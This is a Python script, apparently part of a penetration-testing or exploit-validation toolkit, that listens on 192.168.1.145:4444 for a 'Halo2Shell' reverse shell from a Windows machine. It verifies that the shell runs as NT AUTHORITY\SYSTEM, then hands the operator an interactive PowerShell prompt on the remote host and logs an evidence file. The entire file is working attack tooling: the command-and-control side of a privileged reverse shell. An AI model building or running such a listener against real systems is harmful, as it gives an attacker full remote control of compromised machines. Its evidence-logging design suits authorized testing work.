#!/usr/bin/env python3
"""Interactive listener for the Halo2Shell SYSTEM reverse shell."""
import argparse
import json
import re
import select
import socket
import sys
import time
from datetime import datetime, timezone
from pathlib import Path

PROMPT = b"RAVEN_SHELL_PROMPT>"
READY = b"RAVEN_SHELL_READY>"
PROMPT_TEXT = PROMPT.decode("utf-8")


def recv_until(conn, token, timeout, transcript):
    end = time.time() + timeout
    data = b""
    while token not in data:
        left = end - time.time()
        if left <= 0:
            raise TimeoutError(f"timed out waiting for {token!r}; got {data[-300:]!r}")
        conn.settimeout(left)
        chunk = conn.recv(4096)
        if not chunk:
            raise EOFError("peer closed before marker")
        data += chunk
        transcript.extend(chunk)
    return data.decode("utf-8", "replace")


def run_remote_command(conn, command, timeout, transcript):
    conn.sendall((command + "\r\n").encode("utf-8"))
    return recv_until(conn, PROMPT, timeout, transcript)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="192.168.1.145")
    ap.add_argument("--port", type=int, default=4444)
    ap.add_argument("--nonce", default="")
    ap.add_argument("--timeout", type=int, default=1800)
    ap.add_argument("--evidence", required=True)
    a = ap.parse_args()

    out = Path(a.evidence)
    out.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
    record = {
        "at": datetime.now(timezone.utc).isoformat(),
        "mode": "interactive-system-reverse-shell",
        "bind_host": a.host,
        "port": a.port,
        "expected_nonce": a.nonce or None,
        "connected": False,
        "checks": {},
        "interactive_command_count": 0,
        "timed_out": False,
    }

    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind((a.host, a.port))
    server.listen(1)
    server.settimeout(a.timeout)
    print(f"[*] Listening for the SYSTEM shell on {a.host}:{a.port}", flush=True)

    conn = None
    verification_transcript = bytearray()
    interactive_transcript = bytearray()
    try:
        conn, addr = server.accept()
        record["connected"] = True
        record["peer"] = addr[0]
        record["peer_port"] = addr[1]
        banner = recv_until(conn, READY, 20, verification_transcript)
        record["banner"] = banner
        match = re.search(r"RAVEN_SYSTEM_REVERSE_SHELL_([0-9a-fA-F]+)", banner)
        if not match:
            raise RuntimeError("reverse-shell banner did not contain a nonce")
        nonce = match.group(1)
        record["nonce"] = nonce
        if a.nonce and nonce.lower() != a.nonce.lower():
            raise RuntimeError("reverse-shell banner nonce did not match the run nonce")

        checks_commands = [
            "whoami",
            "whoami /groups",
            "hostname",
            "echo RAVEN_SYSTEM_SHELL_CONFIRMED_" + nonce,
        ]
        rows = []
        for command in checks_commands:
            rows.append({"command": command, "response": run_remote_command(
                conn, command, 20, verification_transcript
            )})
        record["commands"] = rows
        low = "\n".join(row["response"] for row in rows).lower()
        record["checks"] = {
            "banner_nonce": bool(nonce),
            "system_identity": "nt authority\\system" in low,
            "administrators_group": "builtin\\administrators" in low,
            "system_mandatory_level": "system mandatory level" in low,
            "confirmation_marker": ("raven_system_shell_confirmed_" + nonce.lower()) in low,
        }
        record["passed"] = all(record["checks"].values())

        print(f"[+] SYSTEM shell connected from {addr[0]}:{addr[1]}", flush=True)
        print(f"[+] Identity verification: {json.dumps(record['checks'], sort_keys=True)}", flush=True)
        print("[*] Interactive PowerShell session ready.", flush=True)
        print("[*] Enter one command per line. Type 'exit' or press Ctrl-D to close.", flush=True)

        deadline = time.time() + max(10, a.timeout)
        timed_out = False
        while time.time() < deadline:
            sys.stdout.write("PS> ")
            sys.stdout.flush()
            line = None
            while time.time() < deadline:
                try:
                    ready, _, _ = select.select([sys.stdin], [], [], min(1.0, max(0.05, deadline - time.time())))
                except (OSError, ValueError):
                    ready = []
                if ready:
                    line = sys.stdin.readline()
                    break
            if line is None:
                timed_out = True
                break
            if line == "":
                try:
                    conn.sendall(b"exit\r\n")
                except OSError:
                    pass
                print(flush=True)
                break
            command = line.rstrip("\r\n")
            if not command.strip():
                continue
            record["interactive_command_count"] += 1
            if command.strip().lower() in ("exit", "quit"):
                try:
                    conn.sendall(b"exit\r\n")
                except OSError:
                    pass
                break
            try:
                response = run_remote_command(conn, command, 60, interactive_transcript)
            except Exception as exc:
                print(f"\n[!] Shell connection ended: {type(exc).__name__}: {str(exc)[:300]}", flush=True)
                break
            display = response.rstrip()
            if display.endswith(PROMPT_TEXT):
                display = display[:-len(PROMPT_TEXT)].rstrip()
            if display:
                print(display.replace("\r\n", "\n"), flush=True)
        if timed_out:
            record["timed_out"] = True
            try:
                conn.sendall(b"exit\r\n")
            except OSError:
                pass
            print("\n[!] Interactive session timed out.", flush=True)

        record["transcript"] = verification_transcript.decode("utf-8", "replace")
        out.write_text(json.dumps(record, indent=2, sort_keys=True) + "\n")
        print(f"[*] Shell closed. Evidence: {out}", flush=True)
        return 0 if record["passed"] else 1
    except Exception as exc:
        record["error"] = type(exc).__name__ + ": " + str(exc)[:1000]
        record["transcript"] = verification_transcript.decode("utf-8", "replace")
        out.write_text(json.dumps(record, indent=2, sort_keys=True) + "\n")
        print(f"[!] Listener failed: {record['error']}", file=sys.stderr, flush=True)
        return 2
    finally:
        try:
            if conn is not None:
                conn.close()
        except Exception:
            pass
        server.close()


if __name__ == "__main__":
    raise SystemExit(main())
